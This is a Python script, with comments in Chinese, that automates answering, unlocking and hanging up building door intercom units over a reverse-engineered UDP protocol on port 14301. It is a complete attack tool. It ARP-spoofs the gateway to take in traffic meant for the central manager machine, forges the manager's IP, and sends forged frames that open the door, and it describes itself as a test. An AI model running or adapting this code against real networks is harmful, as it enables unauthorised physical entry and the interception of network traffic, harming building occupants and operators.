#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
auto_open.py —— 门口机呼叫自动"接听 / 开门 / 挂断" 单次流程测试

协议：UDP 14301 私有协议（SG 魔数），详见 README.md

流程（可调，见下方常量）：
    收到呼叫 --2s--> 接听(f0b1) --1s--> 开门(f0a0) --1s--> 挂断(f0b2)

为什么需要 ARP：门口机在别的网段，呼叫包经网关直达管理机，本机看不到。
默认模式会临时把"网关到管理机"的 ARP 指向本机，收到后原样转发给管理机
（管理机照常振铃），流程结束立刻恢复 ARP。
加 --listen-only 则不欺骗（需要交换机镜像口，否则收不到）。

用法：
    python auto_open.py
    python auto_open.py --dry-run
    python auto_open.py --target 192.168.52.231
    python auto_open.py --timeout 600

需要：管理员权限 + Npcap + scapy
"""
import sys, os, time, argparse, threading
from datetime import datetime
from collections import deque

try:
    from scapy.all import (conf, get_if_hwaddr, get_if_addr, srp, sendp, sniff,
                           Ether, ARP, IP, UDP, Raw)
except ImportError:
    sys.exit("缺少 scapy，请先执行:  pip install scapy")

# ---------------- 可调参数 ----------------
MANAGER_IP    = "192.168.106.38"   # 中心管理机
SERVER_IP     = "192.168.106.37"   # 中心服务器（只用于识别上报）
PORT          = 14301
DELAY_ANSWER  = 2.0                # 收到呼叫后多久接听
DELAY_OPEN    = 1.0                # 接听后多久开门
DELAY_HANGUP  = 1.0                # 开门后多久挂断
COLLECT_AFTER = 8.0                # 挂断后继续收集回执的时间
WATCH_TIMEOUT = 900                # 最多等多久（秒）
POISON_EVERY  = 3.0                # ARP 欺骗刷新间隔

HERE = os.path.dirname(os.path.abspath(__file__))
LOG_PATH = os.path.join(HERE, "auto_open.log")


def _fix_console():
    for s in (sys.stdout, sys.stderr):
        try:
            s.reconfigure(encoding="utf-8", errors="replace")
        except Exception:
            pass


def log(msg):
    line = f"[{datetime.now().strftime('%H:%M:%S.%f')[:-3]}] {msg}"
    print(line, flush=True)
    try:
        with open(LOG_PATH, "a", encoding="utf-8") as f:
            f.write(line + "\n")
    except Exception:
        pass


# ---------------- 协议层 ----------------

TAG_CALL   = b"\xf0\xb0"
TAG_ANSWER = b"\xf0\xb1"
TAG_OPEN   = b"\xf0\xa0"
TAG_HANGUP = b"\xf0\xb2"
TAG_REPORT = b"\xf0\x39"


def build_frame(payload, devid, counter):
    """32 字节头 + payload（payload 从 0x40 开始）"""
    total = 0x40 + len(payload)
    b = bytearray(total)
    b[0x00:0x04] = bytes([0x08, 0xFF, 0x01, 0x08])
    b[0x10:0x14] = bytes([0x53, 0x47, 0x00, 0x00])          # "SG"
    b[0x18:0x1C] = bytes([0x41, 0x00, 0x00, 0x00])
    b[0x1E:0x20] = (total - 32).to_bytes(2, "little")
    b[0x20:0x24] = (counter & 0xFFFFFFFF).to_bytes(4, "little")
    b[0x24:0x28] = bytes([0x01, 0x01, 0x01, 0x00])
    b[0x28:0x2C] = bytes([0x21, 0x00, 0x01, 0x00])
    b[0x30:0x34] = bytes([0x65, 0x00, 0x00, 0x00])
    b[0x34:0x38] = bytes([0x31, 0x00, 0x01, 0x00])
    b[0x3C:0x40] = devid
    b[0x40:] = payload
    return bytes(b)


def frame_answer(devid, session, counter):
    return build_frame(b"\x21\xaa" + TAG_ANSWER + b"\x00\x01\x05\x00" + session + b"\x04",
                       devid, counter)


def frame_open(devid, counter):
    return build_frame(b"\x21\xaa" + TAG_OPEN + b"\x00\x01\x00\x00", devid, counter)


def frame_hangup(devid, session, counter):
    return build_frame(b"\x21\xaa" + TAG_HANGUP + b"\x00\x01\x04\x00" + session,
                       devid, counter)


def parse_call(pl):
    if len(pl) != 235 or pl[0x42:0x44] != TAG_CALL:
        return None
    return {"devid": pl[0x30:0x34], "session": pl[0x48:0x4C]}


def hexs(b):
    return b.hex(" ")


# ---------------- 网络层 ----------------

class Runner:
    def __init__(self, target=None, listen_only=False, timeout=WATCH_TIMEOUT):
        self.target = target
        self.listen_only = listen_only
        self.watch_timeout = timeout
        self.manager = MANAGER_IP

        self.iface = None
        self.our_ip = None
        self.our_mac = None
        self.mgr_mac = None
        self.gw_ip = None
        self.gw_mac = None
        self.prefix = ""

        self.mac_cache = {}
        self.armed = True
        self.done = threading.Event()
        self.queue = deque()
        self.q_lock = threading.Lock()
        self.stats = {"seen": 0, "fwd": 0, "drop": 0}
        self.counter = 0x40
        self.events = []

    # ---------- 初始化 ----------
    def arp_mac(self, ip, timeout=2):
        if ip in self.mac_cache:
            return self.mac_cache[ip]
        ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                     iface=self.iface, timeout=timeout, retry=2, verbose=0)
        for _, r in ans:
            self.mac_cache[ip] = r.hwsrc.lower()
            return self.mac_cache[ip]
        raise RuntimeError(f"ARP 解析失败: {ip}")

    def resolve(self):
        r = conf.route.route(self.manager)
        self.iface = r[0]
        self.our_ip = get_if_addr(self.iface)
        self.our_mac = get_if_hwaddr(self.iface).lower()

        log(f"iface    : {self.iface}")
        log(f"our      : {self.our_ip}  {self.our_mac}")
        self.mgr_mac = self.arp_mac(self.manager)
        log(f"manager  : {self.manager} -> {self.mgr_mac}")

        # 必须取"与管理机同一块网卡"的默认网关，全局默认路由可能是别的网卡
        self.prefix = ".".join(self.our_ip.split(".")[:3]) + "."
        gw = None
        for r in conf.route.routes:
            if r[3] == self.iface and r[0] == 0 and r[2] not in ("0.0.0.0", self.our_ip):
                gw = r[2]
                break
        if gw is None:
            for r in conf.route.routes:
                if r[3] == self.iface and r[2] not in ("0.0.0.0", self.our_ip):
                    gw = r[2]
                    break
        if gw and not self.listen_only:
            self.gw_ip = gw
            self.gw_mac = self.arp_mac(gw)
            log(f"gateway  : {self.gw_ip} -> {self.gw_mac}")
        else:
            log("gateway  : 未启用（listen-only 或未找到同网卡默认网关）")

    # ---------- ARP 欺骗 ----------
    def poison_once(self):
        if not self.gw_ip:
            return
        sendp(Ether(dst=self.gw_mac, src=self.our_mac) /
              ARP(op=2, hwsrc=self.our_mac, psrc=self.manager,
                  hwdst=self.gw_mac, pdst=self.gw_ip),
              iface=self.iface, verbose=0)

    def poison_loop(self):
        n = 0
        while not self.done.is_set():
            try:
                self.poison_once()
                if n == 0 and self.gw_ip:
                    log(f"ARP 欺骗启动：{self.gw_ip} 现在认为 {self.manager} 在本机")
            except Exception as e:
                log(f"!! poison error: {e}")
            n += 1
            self.done.wait(POISON_EVERY)

    def restore(self):
        if not self.gw_ip:
            return
        log("恢复 ARP ...")
        for _ in range(5):
            try:
                sendp(Ether(dst=self.gw_mac, src=self.mgr_mac) /
                      ARP(op=2, hwsrc=self.mgr_mac, psrc=self.manager,
                          hwdst=self.gw_mac, pdst=self.gw_ip),
                      iface=self.iface, verbose=0)
            except Exception:
                pass
            time.sleep(0.4)
        log("ARP 已恢复")

    # ---------- 转发 ----------
    def sender_loop(self):
        while not self.done.is_set():
            batch = None
            with self.q_lock:
                if self.queue:
                    batch = list(self.queue)
                    self.queue.clear()
            if batch:
                try:
                    sendp(batch, iface=self.iface, verbose=0)
                    self.stats["fwd"] += len(batch)
                except Exception:
                    self.stats["drop"] += len(batch)
            time.sleep(0.005)

    # ---------- 发送 ----------
    def dst_mac_for(self, ip):
        """同网段直接 ARP 目标，跨网段走同网卡的默认网关"""
        if ip.startswith(self.prefix):
            return self.arp_mac(ip)
        if not self.gw_mac:
            return self.arp_mac(ip)
        return self.gw_mac

    def next_counter(self):
        c = self.counter
        self.counter = (self.counter + 1) & 0xFFFFFFFF
        return c

    def send_cmd(self, door_ip, frame, label):
        pkt = (Ether(dst=self.dst_mac_for(door_ip), src=self.our_mac) /
               IP(src=self.manager, dst=door_ip) /
               UDP(sport=PORT, dport=PORT) /
               Raw(frame))
        sendp(pkt, iface=self.iface, verbose=0)
        log(f"TX {label:<4} -> {door_ip}  len={len(frame)}  {hexs(frame)}")

    # ---------- 收包 ----------
    def handle(self, pkt):
        if not pkt.haslayer(IP) or not pkt.haslayer(UDP):
            return
        ip = pkt[IP]
        u = pkt[UDP]
        pl = bytes(u.payload) if u.payload else b""

        # 转发到管理机（保持管理机正常工作）
        if self.gw_ip and ip.dst == self.manager and ip.src != self.our_ip:
            if pkt[Ether].src.lower() != self.our_mac:
                self.stats["seen"] += 1
                with self.q_lock:
                    self.queue.append(Ether(dst=self.mgr_mac, src=self.our_mac,
                                            type=0x0800) / ip.copy())

        if len(pl) < 0x44:
            return
        tag = pl[0x42:0x44]

        if self.armed and ip.dst == self.manager and tag == TAG_CALL:
            info = parse_call(pl)
            if not info:
                return
            if self.target and ip.src != self.target:
                log(f"忽略 {ip.src} 的呼叫（只处理 {self.target}）")
                return
            self.armed = False
            log("=" * 66)
            log(f"收到呼叫  from {ip.src}")
            log(f"  devid  = {info['devid'].hex()}")
            log(f"  session= {info['session'].hex()}")
            threading.Thread(target=self.run_sequence,
                             args=(ip.src, info), daemon=True).start()
            return

        if ip.src != self.manager:
            if tag == TAG_OPEN and ip.dst == self.manager:
                self.events.append(("OPEN", ip.src, time.time()))
                log(f"RX 开门回执  from {ip.src}")
            elif tag == TAG_REPORT and ip.dst == SERVER_IP:
                self.events.append(("REPORT", ip.src, time.time()))
                log(f"RX 开门状态上报 -> 服务器  from {ip.src}")

    # ---------- 主流程 ----------
    def run_sequence(self, door_ip, info):
        devid, session = info["devid"], info["session"]

        log(f"等待 {DELAY_ANSWER:.1f}s 后接听 ...")
        time.sleep(DELAY_ANSWER)
        self.send_cmd(door_ip, frame_answer(devid, session, self.next_counter()), "接听")

        log(f"等待 {DELAY_OPEN:.1f}s 后开门 ...")
        time.sleep(DELAY_OPEN)
        self.send_cmd(door_ip, frame_open(devid, self.next_counter()), "开门")

        log(f"等待 {DELAY_HANGUP:.1f}s 后挂断 ...")
        time.sleep(DELAY_HANGUP)
        self.send_cmd(door_ip, frame_hangup(devid, session, self.next_counter()), "挂断")

        log(f"流程完成，继续收集回执 {COLLECT_AFTER:.0f}s ...")
        t0 = time.time()
        while time.time() - t0 < COLLECT_AFTER:
            time.sleep(0.3)

        n_open = len([e for e in self.events if e[0] == "OPEN"])
        n_rep = len([e for e in self.events if e[0] == "REPORT"])
        log("=" * 66)
        log(f"结果：开门回执 {n_open} 个，服务器上报 {n_rep} 个")
        if n_open:
            log("门口机已执行开门指令（物理门是否打开请以现场为准）")
        else:
            log("未收到开门回执 —— 门口机没有接受开门指令")
        self.done.set()

    # ---------- 运行 ----------
    def run(self):
        self.resolve()
        if self.gw_ip:
            threading.Thread(target=self.poison_loop, daemon=True).start()
            time.sleep(1.0)
        threading.Thread(target=self.sender_loop, daemon=True).start()

        if self.gw_ip:
            bpf = f"ether dst {self.our_mac}"
        else:
            bpf = f"udp port {PORT}"
        log(f"等待呼叫 ... (BPF: {bpf}, 超时 {self.watch_timeout}s)")

        deadline = time.time() + self.watch_timeout

        def watchdog():
            while not self.done.is_set():
                if time.time() > deadline:
                    log("等待超时，退出")
                    self.done.set()
                    return
                time.sleep(0.5)

        threading.Thread(target=watchdog, daemon=True).start()
        try:
            sniff(iface=self.iface, filter=bpf, prn=self.handle, store=False,
                  stop_filter=lambda p: self.done.is_set())
        except KeyboardInterrupt:
            log("用户中断")
        finally:
            self.done.set()
            time.sleep(0.3)
            self.restore()
            log(f"统计: seen={self.stats['seen']} fwd={self.stats['fwd']} drop={self.stats['drop']}")


def dry_run():
    devid = bytes.fromhex("2077fc02")
    sess = bytes.fromhex("5dee5c02")
    cases = [("接听 f0b1", frame_answer(devid, sess, 0x40)),
             ("开门 f0a0", frame_open(devid, 0x45)),
             ("挂断 f0b2", frame_hangup(devid, sess, 0x46))]
    for name, fr in cases:
        log(f"--- {name}  len={len(fr)}")
        for i in range(0, len(fr), 16):
            print(f"    {i:04x}  {fr[i:i+16].hex(' ')}")
    log("对照：接听=77B, 开门=72B, 挂断=76B")


def main():
    _fix_console()
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", help="只对指定门口机 IP 生效")
    ap.add_argument("--listen-only", action="store_true", help="不做 ARP 欺骗（需镜像口）")
    ap.add_argument("--timeout", type=int, default=WATCH_TIMEOUT, help="等待呼叫的超时秒数")
    ap.add_argument("--dry-run", action="store_true", help="只打印报文")
    args = ap.parse_args()

    log("=" * 66)
    log("auto_open 启动")
    if args.dry_run:
        dry_run()
        return 0
    try:
        Runner(target=args.target, listen_only=args.listen_only,
               timeout=args.timeout).run()
    except RuntimeError as e:
        log(f"错误: {e}")
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main())
